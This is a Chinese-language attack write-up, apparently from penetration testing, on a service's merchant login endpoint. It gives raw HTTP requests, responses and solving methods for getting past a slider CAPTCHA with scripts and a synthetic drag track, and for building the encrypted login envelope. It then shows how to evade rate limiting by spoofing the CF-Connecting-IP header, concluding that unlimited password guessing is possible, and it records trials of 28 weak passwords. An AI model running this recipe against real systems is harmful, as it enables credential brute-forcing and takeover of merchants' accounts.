# 16688 商家端 /merchantApi/Auth/login：滑块 ticket 闸门纯脚本绕过 + 频控按 CF-Connecting-IP 头分桶

## 0. 前置与通道（不满足则全部假阴性）
- 零账号、零 Cookie、零登录态。
- **必须直连**：Python `ssl` 裸 socket（不设 ALPN）或 `curl -k -4 --noproxy '*'`。经 mitm 代理访问该域会 TLS `unexpected eof`。
- 所有请求必须带 `CF-Connecting-IP`，否则阿里 ESA 恒回 `520 / 0B`。
- `captchaStart` 与 `captchaCheck` 必须在**同一条 TLS keep-alive 连接**内（换连接 challengeId 失效）。
- 串行 ≥4.2s/发。

## 1. 滑块素材零鉴权全量下发
```
POST /merchantApi/Common/captchaStart HTTP/1.1
Host: <target>
Content-Type: application/json
CF-Connecting-IP: 127.0.0.1

{}
```
→ 200 / 16188B
```json
{"code":1,"msg":"success","data":{
  "challengeId":"<32hex>","boardWidth":300,"boardHeight":150,
  "pieceSize":52,"pieceTop":73,
  "background":"data:image/png;base64,iVBOR...",
  "piece":"data:image/png;base64,iVBOR..."}}
```
判据：完整原图 + 带 alpha 拼图块 + 全套几何参数一次给全 ⇒ 求解所需信息全在验证者手里。

## 2. 离线求解缺口（0 发包）
- 法 A：解码两图，灰度 `|gx|+|gy|` 梯度，`alpha>60` 作拼图掩膜，对背景做归一化互相关，取最大相关点 xA。
- 法 B：梯度幅值 top-30% 二值化后做 Jaccard，取最大点 xB。
- 两法必须同点（服务端判据要求）：实测 `corr=0.8595 xA=170` ｜ `jaccard=0.7034 xB=170` → `slideX=170`。
- 依赖 numpy + Pillow。

## 3. 换票（同一 keep-alive 连接）
```json
POST /merchantApi/Common/captchaCheck
{"challengeId":"<上一步>","slideX":170,
 "track":[{"t":1794541572000,"x":0}, ...共 28 点 ease-out..., {"t":1794541573100,"x":170}]}
```
→ 200 / 97B
```json
{"code":1,"msg":"success","time":1794541613,"data":{"ticket":"<32 字符>"}}
```
判据：拿到 32 字符 ticket。服务端不校验拖拽时长/加速度/真实事件，纯合成轨迹可通过；单轮 20+ 次换票 0 失败（不同 slideX 也稳定出票：68→…、192→…）。

## 4. 信封公钥与离线构造
```
POST /merchantApi/Auth/cryptoConfig  body {}
```
→ 200 / 613B
```json
{"code":1,"data":{"enabled":1,"kid":"v20260723142700",
  "alg":"RSA-OAEP-256+AES-256-GCM","ts_ttl":300,
  "public_key":"-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkq..."}}
```
信封构造：
- 随机 32B AES key / 12B IV / 16B tag；
- 明文 `{"email":"...","password":"...","ticket":"<32 字符>"}`；
- `ek = base64(RSA-OAEP-SHA1(aes_key, public_key))`（注意实际实现走 SHA-1，不是 alg 字面写的 OAEP-256）；
- `aad = "{kid}.{ts}.{nonce}"`，nonce 为 32 hex；
- 提交体：`{"kid","ek","iv","ciphertext","tag","ts","nonce","aad"}`。
- 依赖 pycryptodome。

## 5. 四态判据（按长度 + 文案，别只看 code）
| 观测 | 含义 |
|---|---|
| 200 / 70B `{"code":0,"msg":"请完成安全验证"}` | ticket 未通过 |
| 200 / 70B `{"code":0,"msg":"邮箱格式不正确"}` | email 不是邮箱形态（裸账号名全在此被拒） |
| 200 / 73B `{"code":0,"msg":"邮箱或密码不正确"}` | 已进入口令校验（ticket 闸门已越过） |
| 200 / 81B `{"code":0,"msg":"操作频繁请10分钟后重试"}` | 命中该 IP 桶的频控 |

## 6. 频控绕过（核心）
桶键 = 请求头 `CF-Connecting-IP` 的值，客户端可任意写。
- 固定 `127.0.0.1` 连打 6 发：i1/i2 = 73B；i3–i6 全 81B。
- 改 `CF-Connecting-IP: 127.0.0.2` → 立刻 200/73B（md5 5e35a2a3…）；改 `10.9.9.9` → 200/73B（md5 313c1443…）。
- 再改回 `127.0.0.1` → 仍 81B（md5 e9314ede…，旧桶未解除）⇒ 桶键确为该头值。
- 固定 `CF-Connecting-IP: 127.0.0.3` 连发 4 发 → 4/4 全 73B，无 81B ⇒ `127.0.0.0/8` 疑落应用层「本机白名单」豁免分支。

⇒ 任何人可零凭据、无限量、无人机校验地在线猜商家口令。

## 7. 阴性对照
- 不带 ticket 登录：恒 200/70B「请完成安全验证」（md5 37f48667…）；带 ticket：200/73B（md5 3ffd2120…）⇒ ticket 是必要条件且被真实接受。
- `password` 传 JSON 数组 `["x"]`（email=`admin@<mail-domain>`）：200/73B「邮箱或密码不正确」，无 500/TypeError ⇒ 无账号存在性 oracle。
- 28 组站点派生弱口令全 73B code=0，未命中；`email` 传裸名（admin/administrator/manage/…）→ 70B「邮箱格式不正确」。

## 8. 失败常见原因
1. 经代理访问 → TLS eof，全 000/假阴性。
2. 没带 `CF-Connecting-IP` → 阿里 ESA 520/0B。
3. `captchaStart` 与 `captchaCheck` 分属两条连接 → challengeId 失效。
4. 两法未同点（互相关峰与 Jaccard 峰不一致）→ 服务端拒绝，重新取新 challenge。
5. JSON 键序/空格不一致 → 信封校验失败。
6. 拿 70B 就以为票无效：先看是不是「邮箱格式不正确」——email 必须是邮箱形态。
7. 把 adminApi 的 73/76/81B 三态套到 merchantApi：两套口径不同，勿混用。